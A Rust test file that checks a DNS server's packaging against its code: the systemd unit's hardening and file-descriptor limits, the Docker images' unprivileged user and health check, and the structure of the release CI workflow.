//! What the files in `packaging/` must be true of.
//!
//! Nothing compiles a unit file or a Dockerfile, so without this test they drift from the code
//! and nobody finds out until an install fails. `.github/workflows/release.yml` and
//! `.github/workflows/ci.yml` run them for real, which is the other half: they start the image and
//! install the unit on a systemd host. This half is the part that runs in a second, on every
//! `cargo test`, on any platform.
//!
//! The test that earns its place is the last one. The unit and the installer name two roots as
//! text, the code compiles them in, and a change to the code cannot fail a file that only mentions
//! them.

// A test panics where a program would answer, and that is the point of `expect` here: the message
// says which step of the setup failed.
#![allow(clippy::expect_used)]

use std::path::PathBuf;

/// The workspace root, from this crate.
fn root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .expect("the workspace root is one directory up")
        .to_path_buf()
}

/// One file under `packaging/`, as text.
fn packaged(name: &str) -> String {
    let path = root().join("packaging").join(name);
    std::fs::read_to_string(&path).unwrap_or_else(|error| panic!("{}: {error}", path.display()))
}

/// The lines that are not comments, which is what a reader of a value cares about.
///
/// A `#` comment in an ini file, a Dockerfile and a shell script all start the line, so one
/// rule covers the three.
fn live(text: &str) -> Vec<&str> {
    text.lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with('#'))
        .collect()
}

/// The lines of a shell script that it runs, rather than the ones it prints.
///
/// A heredoc body is text, and this script's body names the two commands an operator runs next.
/// Reading those as commands the script runs is what the first version of the test did.
fn commands(text: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut inside = false;
    for line in text.lines() {
        let trimmed = line.trim();
        if inside {
            inside = trimmed != "EOF";
            continue;
        }
        if trimmed.contains("<<'EOF'") || trimmed.contains("<<EOF") {
            inside = true;
            continue;
        }
        if !trimmed.is_empty() && !trimmed.starts_with('#') {
            out.push(trimmed);
        }
    }
    out
}

/// The setting `name` in an ini file, from the lines that are not comments.
fn setting(text: &str, name: &str) -> Option<String> {
    live(text).iter().find_map(|line| {
        line.strip_prefix(name)?
            .strip_prefix('=')
            .map(str::to_string)
    })
}

/// Both roots are writable, which is the line a hardened unit gets wrong.
///
/// `ProtectSystem=strict` makes the whole filesystem read-only. The config root is written as
/// well as read: the config manager projects the running generation into it, and it picks a hand
/// edit up from it. A unit that allows only the state root breaks on the first change.
#[test]
fn the_unit_lets_the_server_write_both_roots() {
    let unit = packaged("tadoru.service");

    // Without this line `ReadWritePaths` gives back nothing, because nothing was taken away. The
    // first version of this test asserted the paths alone, so deleting the hardening passed it.
    assert_eq!(
        setting(&unit, "ProtectSystem").as_deref(),
        Some("strict"),
        "ReadWritePaths only means something where the filesystem starts read-only"
    );

    // bootstrap.toml names the other two roots and belongs to root. Its own mode cannot protect it,
    // because the service owns the directory around it and can put its own file there. The mount is
    // what protects it, and the leading `-` is for the usual case of no such file.
    assert_eq!(
        setting(&unit, "ReadOnlyPaths").as_deref(),
        Some("-/etc/tadoru/bootstrap.toml"),
        "the service can replace bootstrap.toml through the directory it owns"
    );

    let allowed = setting(&unit, "ReadWritePaths").expect("the unit sets ReadWritePaths");
    for root in ["/etc/tadoru", "/var/lib/tadoru"] {
        assert!(
            allowed.split_whitespace().any(|path| path == root),
            "ReadWritePaths is `{allowed}`, which leaves {root} read-only"
        );
    }

    // systemd mounts a ConfigurationDirectory read-only for the service, so it is the wrong way
    // to make the config root. The unit says so in a comment, and this is the test that keeps
    // somebody from taking the comment out along with the line.
    assert!(
        setting(&unit, "ConfigurationDirectory").is_none(),
        "ConfigurationDirectory is read-only to the service, so it cannot hold the config root"
    );
}

/// The privilege story: one capability, no root, and nothing that can gain more.
#[test]
fn the_unit_asks_for_one_capability_and_no_root() {
    let unit = packaged("tadoru.service");
    assert_eq!(
        setting(&unit, "AmbientCapabilities").as_deref(),
        Some("CAP_NET_BIND_SERVICE"),
        "the one capability the server needs is the right to bind port 53"
    );
    assert_eq!(
        setting(&unit, "CapabilityBoundingSet").as_deref(),
        Some("CAP_NET_BIND_SERVICE"),
        "the bounding set holds the ambient one alone, or the process can gain others"
    );
    assert_eq!(setting(&unit, "NoNewPrivileges").as_deref(), Some("true"));

    let user = setting(&unit, "User").expect("the unit names a user");
    assert_ne!(user, "root", "the binary never runs as root");
    assert_eq!(user, "tadoru");
}

/// The runtime directory comes from systemd, and the command line names no root.
///
/// `RuntimeDirectory` makes /run/tadoru, and `RuntimeDirectoryPreserve=yes` keeps it from a stop
/// to the next start, so a query log in memory survives a restart and a reboot empties it.
/// A start takes over the socket that a
/// stopped server left, and the workflow shows it. `ExecStart` passes no root, because the
/// compiled-in defaults are already the three the unit creates and allows. An earlier draft passed
/// `--data-dir /var/lib/tadoru`, which puts the config root inside the state root.
#[test]
fn the_unit_names_no_root_on_the_command_line() {
    let unit = packaged("tadoru.service");
    assert_eq!(
        setting(&unit, "RuntimeDirectory").as_deref(),
        Some("tadoru")
    );
    assert_eq!(
        setting(&unit, "RuntimeDirectoryMode").as_deref(),
        Some("0750")
    );
    assert_eq!(
        setting(&unit, "RuntimeDirectoryPreserve").as_deref(),
        Some("yes"),
        "a stop keeps /run/tadoru, and a query log in memory with it"
    );

    let start = setting(&unit, "ExecStart").expect("the unit has an ExecStart");
    for flag in ["--data-dir", "--config-dir", "--state-dir", "--runtime-dir"] {
        assert!(
            !start.contains(flag),
            "ExecStart is `{start}`, and {flag} moves a root away from the one this unit allows"
        );
    }
}

/// The descriptor limit covers both socket budgets the code sets.
///
/// systemd's default soft limit is 1024, which one busy TCP listener passes on its own. A server
/// past the limit fails every accept, which is a transport down rather than a slow one. The
/// listener survives that now, and this test is what keeps the condition rare: a raise of either
/// budget past the unit fails here rather than in somebody's logs.
///
/// The connection budget is per listening address, which review found. So the limit is held to
/// four of them, and the unit says that a node with more needs it raised. Review also found the
/// first version of this counting the connections alone: a listening address costs one socket for
/// TCP and up to 256 for the UDP workers, and both come out of the same limit.
///
/// An address of `tls_listen`, `https_listen` or `http_listen` is one of the four, and so is
/// `doh.sock`. Each has the connection budget of TCP and its own listening socket, and no UDP
/// worker, so each costs less than a plain address. The four are therefore counted at the cost of a
/// plain one, whatever the mix.
///
/// An address of `quic_listen` or `http3_listen` is not one of the four. A QUIC endpoint serves
/// every connection on its one UDP socket, so it costs that socket and its handle, whatever its
/// connections. The test counts four of them on top, at two descriptors each.
///
/// An address of `api_listen` or `console_listen` is a door of the API, and not one of the four
/// either. A door has its own cap of connections, `api::tcp::CONNECTIONS`, and its listening
/// socket. The test counts two doors on top, one of each list, at that weight.
///
/// Each socket of a listener of DNS has one handle more, a second descriptor of the same socket
/// that the task serving it holds, so that a revision can set its buffers and its backlog: each
/// UDP worker, each TCP listening socket and each QUIC socket. `doh.sock` and the doors have none.
///
/// A revision that replaces a listener binds the new sockets in its preflight, while the old ones
/// still serve with their connections, and the commit stops the old ones after.
/// Review found that a revision replacing two busy
/// plain addresses passed the limit of 8192. So the test counts a
/// revision that replaces every listener at once, the connections of the old and the new listeners
/// together after its commit, and the other files of the process on top.
/// `listeners::tests::a_listener_costs_two_descriptors_a_socket_and_a_replacement_holds_both`
/// counts the descriptors of a real bind and replacement.
#[test]
fn the_unit_allows_a_descriptor_for_every_socket() {
    /// Listeners the limit has to cover, of `listen`, `tls_listen`, `https_listen`, `http_listen`
    /// and `doh.sock` together. The lists take any number.
    const LISTENERS: usize = 4;

    let unit = packaged("tadoru.service");
    let allowed: usize = setting(&unit, "LimitNOFILE")
        .expect("the unit sets a descriptor limit")
        .parse()
        .expect("LimitNOFILE is one number");

    // One listening address at its worst: the connections, the listening socket
    // itself, and one socket per UDP worker at the top of the configured range. Each of those
    // sockets has a handle, so they count twice.
    let workers = usize::try_from(settings::Node::WORKERS.1).expect("the worker range fits");
    let plain = server::tcp::MAX_CONNECTIONS + 2 * (1 + workers);
    // A TLS, HTTPS or HTTP address, or `doh.sock`: the connections, the listening socket and its
    // handle. The three TCP kinds accept through the loop of `tcp.rs`, and the socket holds the
    // same cap, so they share one budget.
    let tls = server::tcp::MAX_CONNECTIONS + 2;
    // The guard of the sentence above: a TLS listener that grows a socket of its own fails here,
    // and this test then has to count the two kinds apart.
    assert!(tls <= plain, "a TLS address costs more than a plain one");
    // QUIC addresses, at one socket and its handle each: quinn keeps one UDP socket per endpoint.
    const QUIC_LISTENERS: usize = 4;
    let quic = 2;
    // Doors of the API, one of `api_listen` and one of `console_listen`: the connections and
    // the listening socket.
    const DOORS: usize = 2;
    let door = api::tcp::CONNECTIONS + 1;
    // A revision that replaces every one of them: the new sockets and their handles, and a new
    // listening socket for each door.
    let replaced = LISTENERS * 2 * (1 + workers) + QUIC_LISTENERS * quic + DOORS;
    // The commit starts the new listeners before it stops the old ones, the abort of a task ends
    // its connections a moment later, and a door drains its own. So for a while the connections of
    // the new listeners come on top of the old.
    let reconnected = LISTENERS * server::tcp::MAX_CONNECTIONS + DOORS * api::tcp::CONNECTIONS;
    // The other files of the process: the databases and their journals, the log, the watch of
    // the configuration, the runtime, and the management socket with its clients. A count by
    // hand, with room.
    const OTHER_FILES: usize = 256;
    let sockets = LISTENERS * plain
        + QUIC_LISTENERS * quic
        + DOORS * door
        + resolver::client::DEFAULT_MAX_SOCKETS
        + replaced
        + reconnected
        + OTHER_FILES;
    // The control: a limit of 14,000, above the count without the connections of the new
    // listeners, is refused.
    assert!(
        14_000 <= sockets,
        "{sockets} descriptors fit a limit of 14000"
    );
    assert!(
        allowed > sockets,
        "LimitNOFILE is {allowed}, and {LISTENERS} listeners, {QUIC_LISTENERS} QUIC addresses, \
         {DOORS} doors of the API, the outbound sockets, a revision that replaces them all with \
         their connections and the other files need {sockets}"
    );
}

/// The address families the server uses, and no other.
///
/// AF_UNIX is the management socket. AF_NETLINK is not here: the system C library asks for it to
/// sort the addresses a blocklist fetch resolves, and it resolves without it. The packaging
/// workflow asks glibc that question under systemd, and it fails the day the answer changes.
#[test]
fn the_unit_allows_the_families_the_server_uses() {
    let unit = packaged("tadoru.service");
    let allowed =
        setting(&unit, "RestrictAddressFamilies").expect("the unit restricts address families");
    let mut families: Vec<&str> = allowed.split_whitespace().collect();
    families.sort_unstable();
    assert_eq!(
        families,
        ["AF_INET", "AF_INET6", "AF_UNIX"],
        "RestrictAddressFamilies is `{allowed}`"
    );
}

/// The eleven lines that take rights from a faulty process.
const TAKEN_AWAY: [(&str, &str); 11] = [
    ("SystemCallFilter", "@system-service"),
    ("SystemCallErrorNumber", "EPERM"),
    ("SystemCallArchitectures", "native"),
    ("ProtectKernelLogs", "true"),
    ("ProtectClock", "true"),
    ("ProtectHostname", "true"),
    ("ProtectProc", "invisible"),
    ("RestrictRealtime", "true"),
    ("PrivateIPC", "true"),
    ("RemoveIPC", "true"),
    ("UMask", "0027"),
];

/// What is wrong with the hardening lines of a unit text, or nothing. A key must have exactly one
/// live line with its value: a second line of the key, such as an empty `SystemCallFilter=` that
/// resets the filter or a later `UMask=0022`, wins in systemd. `ProcSubset` hides files of /proc
/// that the server reads, and `DevicePolicy` adds nothing to `PrivateDevices`.
fn hardening_faults(unit: &str) -> Vec<String> {
    let mut faults = Vec::new();
    for (name, value) in TAKEN_AWAY {
        let lines: Vec<&str> = live(unit)
            .into_iter()
            .filter(|line| {
                line.strip_prefix(name)
                    .is_some_and(|rest| rest.trim_start().starts_with('='))
            })
            .collect();
        if lines != [format!("{name}={value}")] {
            faults.push(format!(
                "{name} must be one line, {name}={value}, and is {lines:?}"
            ));
        }
    }
    for name in ["ProcSubset", "DevicePolicy"] {
        if setting(unit, name).is_some() {
            faults.push(format!("{name} is in the unit"));
        }
    }
    faults
}

/// Each line is in the unit once, and `ProcSubset` is not. A lost line shows here.
#[test]
fn the_unit_takes_the_rights_the_server_does_not_use() {
    let faults = hardening_faults(&packaged("tadoru.service"));
    assert!(faults.is_empty(), "{faults:#?}");
}

/// A line that resets a value, added after the right one, is caught.
#[test]
fn a_line_that_resets_a_hardening_value_is_caught() {
    let unit = packaged("tadoru.service");
    for reset in [
        "SystemCallFilter=",
        "UMask=0022",
        "ProtectProc=default",
        "ProcSubset=pid",
    ] {
        let faults = hardening_faults(&format!("{unit}\n{reset}\n"));
        assert!(!faults.is_empty(), "the line `{reset}` passed");
    }
    let lost = unit.replace("RemoveIPC=true", "");
    assert!(!hardening_faults(&lost).is_empty(), "a lost line passed");
}

/// The two images: the one of a developer and a pull request, and the one of a release, which
/// copies the binaries of the release build into the same layout.
const DOCKERFILES: [&str; 2] = ["Dockerfile", "release/Release.Dockerfile"];

/// The image runs unprivileged, holds one volume, and keeps the socket out of it.
#[test]
fn the_image_runs_as_a_number_with_one_volume() {
    for name in DOCKERFILES {
        a_number_with_one_volume(name);
    }
}

fn a_number_with_one_volume(name: &str) {
    let file = packaged(name);
    let lines = live(&file);

    // The last USER is the one the container runs as, so finding the line anywhere is not enough.
    // A `USER root` after it would pass a test that only searched.
    let last_user = lines.iter().rfind(|line| line.starts_with("USER "));
    assert_eq!(
        last_user.copied(),
        Some("USER 65532:65532"),
        "{name}: the image runs as the numbered nonroot user, because it holds no /etc/passwd"
    );

    let volumes: Vec<&&str> = lines
        .iter()
        .filter(|line| line.starts_with("VOLUME"))
        .collect();
    assert_eq!(
        volumes.len(),
        1,
        "{name}: one volume holds both roots, and these are {volumes:?}"
    );
    assert!(
        volumes[0].contains("/data"),
        "{name}: the volume is /data, and this is {:?}",
        volumes[0]
    );

    // The directories the volume and the socket need, with their owner. Docker makes a mount
    // point root-owned, so without the owner the first start stops at
    // `/data/config/bootstrap.toml: Permission denied (os error 13)`. Found by running it.
    for made in ["/data", "/run/tadoru"] {
        assert!(
            lines.iter().any(|line| line.starts_with("COPY")
                && line.contains("--chown=65532:65532")
                && line.ends_with(made)),
            "{name}: nothing copies {made} in owned by 65532, so the server cannot write there"
        );
    }

    // The socket is not data, so it has no business surviving the container that made it. A bind
    // mount is also often a filesystem that cannot hold a socket at all.
    assert!(
        !lines.iter().any(|line| line.starts_with("CMD")
            && line.contains("--runtime-dir")
            && line.contains("/data")),
        "{name}: the runtime directory stays out of the data volume"
    );
}

/// The health check runs the binary directly, because distroless has no shell.
#[test]
fn the_image_health_check_needs_no_shell() {
    for name in DOCKERFILES {
        health_check_with_no_shell(name);
    }
}

fn health_check_with_no_shell(name: &str) {
    let file = packaged(name);
    assert!(
        file.contains("gcr.io/distroless/cc-debian12"),
        "{name}: the final stage is distroless, which is what makes the shell rule matter"
    );

    let lines = live(&file);
    let at = lines
        .iter()
        .position(|line| line.starts_with("HEALTHCHECK"))
        .unwrap_or_else(|| {
            panic!("{name}: the image declares a HEALTHCHECK, or a supervisor has nothing to read")
        });
    // The declaration and the line after it, because the command is usually on a continuation. A
    // version of this test searched for either, so an ordinary CMD passed it with no HEALTHCHECK.
    let text = lines[at..lines.len().min(at + 2)].join(" ");
    assert!(
        text.contains("[\"/usr/bin/tadoru\""),
        "{name}: the health check is the exec form, because there is no shell to parse a string: {text}"
    );
    assert!(
        text.contains("health"),
        "{name}: the health check runs `tadoru health`: {text}"
    );
}

/// The instructions of a Dockerfile, each with its continuation lines joined to it.
fn instructions(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut open: Option<String> = None;
    for line in live(text) {
        let (part, continues) = match line.strip_suffix('\\') {
            Some(part) => (part.trim_end(), true),
            None => (line, false),
        };
        let joined = match open.take() {
            Some(start) => format!("{start} {part}"),
            None => part.to_owned(),
        };
        if continues {
            open = Some(joined);
        } else {
            out.push(joined);
        }
    }
    out.extend(open);
    out
}

/// The release image compiles nothing and runs nothing on the target platform, so no build runs
/// under emulation, and its binary is the whole top layer that `cargo xtask release check-payload`
/// reads.
#[test]
fn the_release_image_runs_nothing_on_its_platform_and_copies_the_binary_last() {
    let file = packaged("release/Release.Dockerfile");
    let all = instructions(&file);
    let mut stage_on_build_platform = None;
    for line in &all {
        if line.starts_with("FROM ") {
            stage_on_build_platform = Some(line.contains("--platform=$BUILDPLATFORM"));
            // A tag alone moves, so two builds of one commit could start from other bytes.
            let pinned = line.split_whitespace().any(|word| {
                word.split_once("@sha256:").is_some_and(|(_, hex)| {
                    hex.len() == 64
                        && hex
                            .bytes()
                            .all(|byte| matches!(byte, b'0'..=b'9' | b'a'..=b'f'))
                })
            });
            assert!(
                pinned,
                "a base of the release image is not pinned by digest: {line}"
            );
        }
        if line.starts_with("RUN ") {
            assert_eq!(
                stage_on_build_platform,
                Some(true),
                "a stage of the target platform runs a command: {line}"
            );
        }
        assert!(
            !(line.starts_with("RUN ") && line.contains("cargo")),
            "the release image compiles nothing: {line}"
        );
    }
    let last_stage = all
        .iter()
        .rposition(|line| line.starts_with("FROM "))
        .expect("the image has a stage");
    assert!(
        !all[last_stage].contains("--platform"),
        "the final stage is of the target platform: {}",
        all[last_stage]
    );

    // A filesystem instruction makes a layer, so the binary must be the last of them.
    let layers = ["COPY ", "ADD ", "RUN ", "WORKDIR "];
    let last = all
        .iter()
        .rfind(|line| layers.iter().any(|kind| line.starts_with(kind)))
        .expect("the image copies files");
    let words: Vec<&str> = last.split_whitespace().collect();
    let paths: Vec<&str> = words[1..]
        .iter()
        .copied()
        .filter(|word| !word.starts_with("--"))
        .collect();
    assert!(
        last.starts_with("COPY ")
            && words.contains(&"--chown=0:0")
            && words.contains(&"--chmod=0755")
            && paths.len() == 2
            && paths[1] == "/usr/bin/tadoru",
        "the last layer copies the binary alone, owned by root at 0755: {last}"
    );
}

/// One file of `.github/workflows/`, as text.
fn workflow(name: &str) -> String {
    let path = root().join(".github/workflows").join(name);
    std::fs::read_to_string(&path).unwrap_or_else(|error| panic!("{}: {error}", path.display()))
}

/// The release workflow, as text.
fn release_workflow() -> String {
    workflow("release.yml")
}

/// The lines of `text` after the line `start`, up to the first line indented `indent` spaces or
/// less, joined with single spaces.
fn block_after(text: &str, start: &str, indent: usize) -> String {
    let lines: Vec<&str> = text.lines().collect();
    let at = lines
        .iter()
        .position(|line| *line == start)
        .unwrap_or_else(|| panic!("the workflow has no line `{start}`"));
    let body: Vec<&str> = lines[at + 1..]
        .iter()
        .take_while(|line| line.len() - line.trim_start().len() > indent)
        .flat_map(|line| line.split_whitespace())
        .collect();
    body.join(" ")
}

/// The workflow builds the release image with the flags that check-payload counts on, in the
/// command itself rather than anywhere in the file.
#[test]
fn the_release_workflow_builds_the_image_for_check_payload() {
    let workflow = release_workflow();
    let lines: Vec<&str> = workflow.lines().map(str::trim).collect();
    let at = lines
        .iter()
        .position(|line| line.starts_with("docker buildx build "))
        .expect("release.yml builds the image with buildx");
    let mut command = Vec::new();
    for line in &lines[at..] {
        command.push(line.trim_end_matches('\\').trim_end());
        if !line.ends_with('\\') {
            break;
        }
    }
    let command = command.join(" ");
    for flag in [
        "--platform linux/amd64,linux/arm64",
        "--provenance=false",
        "--sbom=false",
        "-f packaging/release/Release.Dockerfile",
        "--output \"type=oci,",
        ",compression=gzip,",
    ] {
        assert!(
            command.contains(flag),
            "the image build lacks {flag}: {command}"
        );
    }
}

/// A run joins the group of the workflow before `plan` decides to skip. So the group repeats the
/// condition of `plan`, and a run that cannot release never cancels a release that waits.
#[test]
fn the_release_group_takes_the_condition_of_plan() {
    let workflow = release_workflow();
    let condition = block_after(&workflow, "    if: >-", 4);
    let group = block_after(&workflow, "  group: >-", 2);
    assert_eq!(
        group,
        format!(
            "${{{{ ({condition}) && format('release-{{0}}', github.ref) \
             || format('release-skip-{{0}}', github.run_id) }}}}"
        ),
        "the group of release.yml does not repeat the condition of plan"
    );
    // A push that deletes a tag starts no run, so deleting old tags makes no failed runs.
    assert!(
        condition.contains("github.event_name == 'push' && !github.event.deleted"),
        "a deleted tag starts a release run: {condition}"
    );
}

/// `build` selects the toolchain that `plan` read before check-plan runs `cargo metadata`, so the
/// toolchain that the runner names never reads the checkout.
#[test]
fn the_release_build_selects_its_toolchain_before_check_plan() {
    let workflow = release_workflow();
    let build = workflow
        .find("\n  build:\n")
        .expect("release.yml has a job build");
    let job = &workflow[build..];
    let selected = job
        .find("RUSTUP_TOOLCHAIN=$CHANNEL\" >> \"$GITHUB_ENV\"")
        .expect("build selects the channel of plan");
    let checked = job
        .find("release check-plan")
        .expect("build runs check-plan");
    assert!(
        selected < checked,
        "build runs check-plan before it selects its toolchain"
    );
}

/// A run by hand builds and tests main alone, whether releases are enabled or not: each clause of
/// the event of a run by hand also names the ref of main, and no clause admits an event by
/// negation.
#[test]
fn a_run_by_hand_of_the_release_is_of_main_alone() {
    let workflow = release_workflow();
    let clause = "github.event_name == 'workflow_dispatch'";
    let found: Vec<&str> = workflow
        .match_indices(clause)
        .map(|(at, _)| &workflow[at..])
        .collect();
    assert_eq!(
        found.len(),
        2,
        "the condition and the group each name a run by hand once"
    );
    for rest in found {
        assert!(
            rest[clause.len()..].starts_with(" && github.ref == 'refs/heads/main')"),
            "a run by hand is admitted off main: {}",
            rest.lines().next().unwrap_or_default()
        );
    }
    assert!(
        !workflow.contains("github.event_name !="),
        "a condition admits every event but one"
    );
}

/// Every call of mise in `console` and `build` reads the configuration of the checkout alone and keeps the
/// planned toolchain, as the helper's own calls of mise do: a global pin of Rust would otherwise
/// replace the channel before check-plan runs `cargo metadata` again.
#[test]
fn the_release_build_isolates_each_call_of_mise() {
    let workflow = release_workflow();
    let console = workflow
        .find("\n  console:\n")
        .expect("release.yml has a job console");
    let jobs = &workflow[console..];
    let steps: Vec<&str> = jobs.split("\n      - ").skip(1).collect();
    let calls = |line: &str| {
        let line = line.trim();
        !line.starts_with('#') && (line.contains("mise install") || line.contains("mise exec"))
    };
    let isolation = [
        "ceiling=$(dirname \"$GITHUB_WORKSPACE\")",
        "export MISE_GLOBAL_CONFIG_FILE=\"$RUNNER_TEMP/release-mise/global.toml\"",
        "export MISE_SYSTEM_CONFIG_FILE=\"$RUNNER_TEMP/release-mise/system.toml\"",
        "export MISE_CONFIG_DIR=\"$RUNNER_TEMP/release-mise/config\"",
        "export MISE_CEILING_PATHS=\"$ceiling\"",
        "export RUSTUP_TOOLCHAIN=\"$CHANNEL\"",
    ];
    let mut checked = 0;
    for step in steps {
        let lines: Vec<&str> = step.lines().map(str::trim).collect();
        let Some(first) = lines.iter().position(|line| calls(line)) else {
            continue;
        };
        for line in isolation {
            let set = lines.iter().position(|found| *found == line);
            assert!(
                set.is_some_and(|set| set < first),
                "a step calls mise before `{line}`: {}",
                lines[0]
            );
        }
        checked += 1;
    }
    assert_eq!(
        checked, 3,
        "console calls mise in one step, and build in two"
    );
}

/// The jobs of a workflow by name, each as its text up to the next job.
fn jobs(text: &str) -> Vec<(String, String)> {
    let body = &text[text.find("\njobs:\n").expect("the workflow has jobs")..];
    let mut out: Vec<(String, String)> = Vec::new();
    for line in body.lines().skip(2) {
        let name = line
            .strip_prefix("  ")
            .and_then(|rest| rest.strip_suffix(':'));
        match name {
            Some(name) if !name.starts_with([' ', '#']) => {
                out.push((name.to_owned(), String::new()))
            }
            _ => {
                if let Some((_, job)) = out.last_mut() {
                    job.push_str(line);
                    job.push('\n');
                }
            }
        }
    }
    out
}

/// The steps of a job, without the comment lines, which name commands they do not run.
fn steps(job: &str) -> Vec<String> {
    job.split("\n      - ")
        .skip(1)
        .map(|step| {
            step.lines()
                .filter(|line| !line.trim_start().starts_with('#'))
                .collect::<Vec<_>>()
                .join("\n")
        })
        .collect()
}

/// The jobs that test the payload of a release, by name.
const TEST_JOBS: [&str; 4] = ["image", "unit", "installer", "oldest-libc"];

/// The jobs of release.yml that test the payload, each with its text.
fn test_jobs() -> Vec<(String, String)> {
    let found: Vec<(String, String)> = jobs(&release_workflow())
        .into_iter()
        .filter(|(name, _)| TEST_JOBS.contains(&name.as_str()))
        .collect();
    assert_eq!(found.len(), TEST_JOBS.len(), "release.yml lacks a test job");
    found
}

/// The tests of the payload are jobs of release.yml: no called workflow. Each needs `plan` and
/// `build`, takes the payload of `build` and the commit of `plan`, holds a read of the checkout
/// and nothing more, and has no group of its own. `publish` needs each of them.
#[test]
fn the_release_tests_its_payload_in_its_own_jobs() {
    let workflow = release_workflow();
    assert!(
        !workflow.contains("uses: ./.github/workflows/"),
        "release.yml calls another workflow"
    );
    assert!(
        !root().join(".github/workflows/packaging.yml").exists(),
        "packaging.yml is back"
    );
    for (name, job) in test_jobs() {
        for line in [
            "needs: [plan, build]",
            "artifact-ids: ${{ needs.build.outputs.payload-artifact-id }}",
            "ref: ${{ needs.plan.outputs.sha }}",
            "SHA: ${{ needs.plan.outputs.sha }}",
        ] {
            assert!(
                job.lines().any(|found| found.trim() == line),
                "the job {name} lacks `{line}`"
            );
        }
        let text = format!("  {name}:\n{job}");
        assert_eq!(
            block_after(&text, "    permissions:", 4),
            "contents: read",
            "the job {name} holds another token"
        );
        assert!(!job.contains("concurrency:"), "{name} has a group");
    }
    let (_, publish) = jobs(&workflow)
        .into_iter()
        .find(|(name, _)| name == "publish")
        .expect("release.yml has a job publish");
    let needs = format!(
        "needs: [plan, build, {}, macos, sign]",
        TEST_JOBS.join(", ")
    );
    assert!(
        publish.lines().any(|line| line.trim() == needs),
        "publish does not need each test"
    );
}

/// No test job compiles or builds an image: each tests the bytes of `build`.
#[test]
fn the_release_tests_build_nothing() {
    for (name, job) in test_jobs() {
        for step in steps(&job) {
            for build in [
                "docker build",
                "docker buildx build",
                "cargo",
                "docker/build-push-action",
            ] {
                assert!(
                    !step.contains(build),
                    "a step of {name} builds: {}",
                    step.lines().next().unwrap_or_default()
                );
            }
        }
    }
}

/// The line `runs-on` of each test job: an amd64 runner and an arm64 runner, by the entry of the
/// matrix.
const BY_ARCH: &str =
    "runs-on: ${{ matrix.arch == 'arm64' && 'ubuntu-24.04-arm' || 'ubuntu-24.04' }}";

/// The line `runs-on` of the two jobs of the macOS archive: a Mac where the plan names the archive,
/// and Linux where it does not, so the job then does nothing and waits for no Mac.
const BY_PLAN: &str =
    "runs-on: ${{ needs.plan.outputs.macos == 'true' && 'macos-26' || 'ubuntu-24.04' }}";

/// Each test job checks out the planned commit, and checks the payload at once after its
/// download, on a runner of the machine it tests, before it uses a byte of it. Each runs once on
/// an amd64 runner and once on an arm64 runner, and its title and `ARCH` name the entry.
#[test]
fn each_test_job_checks_its_commit_and_its_machine() {
    let mut downloads = 0;
    for (name, job) in test_jobs() {
        let steps = steps(&job);
        for (at, step) in steps.iter().enumerate() {
            if step.starts_with("uses: actions/checkout@") {
                assert!(
                    step.contains("ref: ${{ needs.plan.outputs.sha }}"),
                    "{name} checks out another commit"
                );
            }
            if step.contains("uses: actions/download-artifact@") {
                let next = steps.get(at + 1).map_or("", String::as_str);
                assert!(
                    next.contains("packaging/release/unpack-payload.sh \"$RUNNER_TEMP/release-payload\" \"$SHA\" \"$ARCH\""),
                    "{name} uses the payload before it checks it"
                );
                downloads += 1;
            }
        }
        let lines: Vec<&str> = job.lines().map(str::trim).collect();
        for line in [
            BY_ARCH,
            "arch: [amd64, arm64]",
            "fail-fast: false",
            "ARCH: ${{ matrix.arch }}",
        ] {
            assert!(lines.contains(&line), "{name} lacks `{line}`");
        }
        assert!(
            lines
                .iter()
                .any(|line| line.starts_with("name: ") && line.ends_with(" (${{ matrix.arch }})")),
            "the title of {name} does not name its machine"
        );
    }
    assert_eq!(
        downloads,
        TEST_JOBS.len(),
        "each test job downloads the payload"
    );
    let script = packaged("release/unpack-payload.sh");
    for line in [
        "amd64) machine=x86_64 elf=3e00 ;;",
        "arm64) machine=aarch64 elf=b700 ;;",
        "[ \"$runner\" = \"$machine\" ] || fail \"this runner is $runner, and the job tests $arch\"",
    ] {
        assert!(
            live(&script).contains(&line),
            "unpack-payload.sh lacks `{line}`"
        );
    }
    assert!(
        !script.contains("--emulated"),
        "unpack-payload.sh passes a payload of another machine"
    );
}

/// A release tests each architecture in full, on a machine of its own. The image is the image of
/// the payload, with the binary of the archive, its tools are there before it loads, and its
/// version line is exact.
#[test]
fn a_release_tests_amd64_and_arm64_in_full() {
    let jobs = test_jobs();
    let job = |name: &str| {
        jobs.iter()
            .find(|(found, _)| found == name)
            .map(|(_, job)| job.as_str())
            .unwrap_or_else(|| panic!("release.yml has a job {name}"))
    };
    for (name, title) in [
        ("image", "the image of the payload answers"),
        (
            "unit",
            "the unit of the payload starts, serves and restarts",
        ),
        (
            "installer",
            "the install script of the payload checks each system",
        ),
        ("oldest-libc", "the archive binary runs on glibc 2.31"),
    ] {
        let lines: Vec<&str> = job(name).lines().map(str::trim).collect();
        let line = format!("name: {title} (${{{{ matrix.arch }}}})");
        assert!(lines.contains(&line.as_str()), "{name} lacks `{line}`");
    }
    let at = |job: &[String], text: &str| {
        job.iter()
            .position(|step| step.contains(text))
            .unwrap_or_else(|| panic!("a job lacks `{text}`"))
    };
    let exact = "[ \"$said\" = \"$EXPECTED_VERSION\" ] || {";
    let image = steps(job("image"));
    let load = at(
        &image,
        "skopeo copy --override-os linux --override-arch \"$ARCH\"",
    );
    assert!(
        at(&image, "for tool in skopeo dig; do") < load,
        "image loads before it has skopeo"
    );
    for line in [
        "[ \"$platform\" = \"linux/$ARCH\" ] || {",
        "cmp \"$RUNNER_TEMP/image-tadoru\" \"$ARCHIVE_DIR/tadoru\" || {",
    ] {
        assert_eq!(at(&image, line), load, "the load step lacks `{line}`");
    }
    assert!(image[at(&image, "tadoru-test:ci --version)")].contains(exact));
    let libc = steps(job("oldest-libc"));
    let version = at(&libc, exact);
    assert!(libc[version].contains("--platform \"linux/$ARCH\""));
    // The copy container of `image` goes with its anonymous `/data`.
    let removals: Vec<String> = image
        .iter()
        .flat_map(|step| {
            step.lines()
                .map(str::trim)
                .filter(|line| line.starts_with("docker rm ") && line.contains("\"$id\""))
                .map(str::to_owned)
                .collect::<Vec<_>>()
        })
        .collect();
    assert_eq!(
        removals,
        ["docker rm -v \"$id\""],
        "a copy container keeps its volume"
    );
}

